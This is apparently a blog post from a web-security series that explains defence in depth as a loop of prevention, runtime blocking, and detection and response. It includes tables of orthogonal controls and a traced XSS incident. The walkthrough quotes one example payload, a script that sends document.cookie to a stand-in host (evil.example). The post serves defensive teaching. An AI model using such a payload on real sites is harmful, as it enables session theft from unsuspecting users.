---
title: "Defence in depth: prevent, block in real time, and detect and respond"
date: 2026-12-31
summary: Why single-wall security fails, how the three-stage security loop combines independent layers across design, runtime, and recovery, and when adding more layers actually hurts.
series: web-security
order: 103
part: The map
draft: false
---

**What you'll learn:** why every single security control fails eventually, the difference between true orthogonal layers and redundant copies of the same check, how the three-stage loop (prevent, block in real time, detect and respond) catches a real bug in flight, and how to avoid the alert fatigue and brittle rules that make teams turn defences off.

Every security control fails eventually. A developer reaches for `dangerouslySetInnerHTML` during a deadline and forgets to sanitize a field. A transitive npm dependency ships a vulnerability. A Redis rate-limit store restarts under load. A reverse proxy upgrade drops a header.

If your entire security posture rests on one wall — "React escapes everything," "Cloudflare WAF handles it," or "our middleware checks auth" — that single failure turns directly into a breach. **Defence in depth** assumes any individual layer *will* fail at some point, and places an independent layer behind it so one mistake stays a contained bug rather than a headline.

The cleanest way to organize those layers across a whole web application is a **three-stage loop**:

![Three-stage defence-in-depth loop](diagram:security-three-stage-loop)

## Stage 1: Prevent before code ships (Shift Left)

Prevention aims to eliminate whole classes of bugs before they ever reach production, when fixes cost minutes instead of an incident response:

- **Structural design constraints:** make unsafe paths impossible or awkward by default. Keep session credentials inside **`HttpOnly` cookies** (cookies hidden from browser JavaScript) behind a BFF so frontend code never touches raw tokens; attach PostgreSQL triggers that forbid `UPDATE`/`DELETE` on immutable tables; close all inbound HTTP ports on the origin host with an outbound-only tunnel.
- **Automated CI gates:** enforce reproducible installs (`npm ci`), SHA-pinned GitHub Actions, secret scanning (`gitleaks`), **SAST** (Static Application Security Testing — scanning source code for dangerous sinks before it runs), passive **DAST** (Dynamic Application Security Testing such as OWASP ZAP — probing the live HTTP app for missing security headers and cookie flags), and security end-to-end tests that prove tenant isolation (`404` on foreign IDs), CSRF refusal (`403`), and SSRF blocking on every pull request.

Stage 1 is your highest-leverage investment, yet it has an inherent blind spot: it only catches bugs that existed and were known *at build time*. It cannot stop a zero-day in an upstream library or a novel edge case in a brand-new route.

## Stage 2: Block in real time (Runtime)

Once an attacker sends a malicious request to production, prevention has already run its course. Runtime controls must stop the request in milliseconds without waking a human — each tied to a specific service on the [system-design threat map](/blog/where-attacks-happen):

- **At the edge:** Cloudflare managed **WAF** (Web Application Firewall) rules, DDoS absorption, IP rate limiting on `/auth/*`, and an edge-injected `x-origin-secret` header so direct-to-IP probes fail immediately.
- **In the browser:** **Strict CSP** (Content Security Policy using a per-request `nonce` for SSR or a build-time `sha256` hash for SSG) blocking unauthorized scripts even if HTML injection slips through; `SameSite=Lax` cookies stopping cross-site mutations.
- **At the API and worker:** strict schema validation (Zod), `Origin`/`Sec-Fetch-Site` checks, scoped SQL (`WHERE id = $1 AND tenant_id = $2`), cryptographic webhook signatures over raw bytes, magic-byte upload checks, `publicFetch` IP validation at connect time, and timeouts/circuit breakers so traffic bursts or slow dependencies cannot cascade.
- **At the database and storage:** least-privilege application roles, immutability triggers, and SHA-256 verification on content-addressed objects.

### Orthogonal layers vs redundant checks

Not every extra check counts as defence in depth. Running the same URL regex twice in two Node.js middlewares fails to the exact same bypass (like an IPv4-mapped IPv6 address or a `302` redirect). Real defence in depth pairs controls with **independent failure modes**:

| Threat | Weak "double check" (same failure mode) | Orthogonal layers (independent failure modes) |
| --- | --- | --- |
| **XSS** (malicious JS in browser) | Escaping strings twice in template helpers | Output escaping (React) + Strict CSP (browser enforcement) + `HttpOnly` cookie (limits blast radius) |
| **SSRF** (server tricked into internal call) | Regex blocking `"localhost"` in BFF and API | Resolved-IP check at socket connect + IMDSv2 (session-token metadata lock on cloud host) + private authenticated DB/cache |
| **IDOR** (reading another tenant's ID) | Checking `session` in middleware and handler | AuthN token verify + `WHERE tenant_id = $2` in SQL + cross-tenant e2e test asserting `404` |

If one layer breaks because of a framework bug or a human mistake, the next layer runs in a completely different execution boundary (the browser, the kernel/cloud host, or PostgreSQL) and still holds.

## Stage 3: Detect, respond, and close the loop

Blocking an attack silently is only half the job. You still need to know *that* someone probed your system, *which* layer caught it, and *how* to recover if a layer ever gives way:

- **Application observability:** structured logs and metrics alerts (such as Prometheus and Loki in Grafana) watching spikes in `401`/`403`/`404`/`429`, boundary rejections (origin-secret or invalid webhook signature failures), and SHA-256 integrity mismatches.
- **Browser and cloud telemetry:** CSP violation reports (`report-to`) so blocked client-side XSS attempts do not stay invisible to the backend, plus cloud audit logs (AWS CloudTrail, Cloudflare Security Events).
- **Recovery and feedback:** scheduled non-destructive restore drills on encrypted off-host backups, documented secret rotation, and a blameless postmortem that converts every real incident into **two permanent artifacts**: a new Stage 2 runtime rule and a new Stage 1 regression test in CI.

## Walking one real slip through all three stages

Suppose a developer ships a release note preview using `dangerouslySetInnerHTML` and forgets to sanitize a user-editable title. An attacker saves `<script>fetch("https://evil.example/steal?c="+document.cookie)</script>`.

- **With single-wall security:** React's default escaping was bypassed, so the script runs in every viewer's browser, reads a token from `localStorage`, and exfiltrates the account silently. You find out weeks later from a customer email.
- **With the three-stage loop:**
  1. **Stage 1 (Prevent):** Ideally, SAST flags `dangerouslySetInnerHTML` in code review. Suppose it was approved with a hurried exception and slipped into production anyway.
  2. **Stage 2 (Block in real time):** On SSR pages, the injected `<script>` carries no per-request nonce, so the browser's Strict CSP refuses to execute it. Even if an older browser ignored CSP, the session token lives in an `HttpOnly` cookie behind the BFF, so `document.cookie` returns nothing useful.
  3. **Stage 3 (Detect & respond):** The browser sends a CSP violation report pointing straight to the route and blocked snippet. The team patches the unsafe render, removes the exception, and adds a Playwright regression test to Stage 1 so the same sink can never ship unsanitized again.

## Trade-offs: when more layers actually hurt security

Stacking controls blindly can backfire. Two failure modes show up constantly in real teams:

- **Alert fatigue:** if Stage 3 pages you every time a random internet scanner hits `/wp-login.php`, engineers mute the channel — and miss the real `asset_corrupt` or `origin_refused` alert a month later. Alert on *actionable anomalies* (sustained spikes, boundary violations on real routes, integrity failures), not background internet noise.
- **Brittle runtime rules:** an over-aggressive WAF rule that blocks legitimate customers forces the team to switch the WAF to "log only" or disable it entirely. A CSP that breaks every third-party integration tempts someone to add `'unsafe-inline'`, quietly hollowing out the whole policy.

Aim for **two or three orthogonal, low-maintenance layers** per high-blast-radius threat, verified automatically in CI so they stay enabled over years of code changes.

## How this series maps to the three stages

| Part | Focus | Primary stage |
| --- | --- | --- |
| Part 2 | Browser and frontend (XSS, CSP, Nonce vs Hash, BFF, CSRF) | Prevent + Block |
| Part 3 | Identity, access and APIs (IDOR, OAuth 2.1, rate limits, webhooks) | Prevent + Block |
| Part 4 | Backend, data and edge (SSRF, uploads, DB triggers, tunnels) | Prevent + Block |
| Part 5 | Secrets, supply chain, CI testing, observability, incident response, and five traced attacks | Prevent + Detect & Respond |

> [!PRINCIPLE] Core principle
> Security is not a single wall and not a pile of noisy checklists. Pair two or three independent layers across prevention, real-time blocking, and detection — and turn every real incident into a permanent CI test.
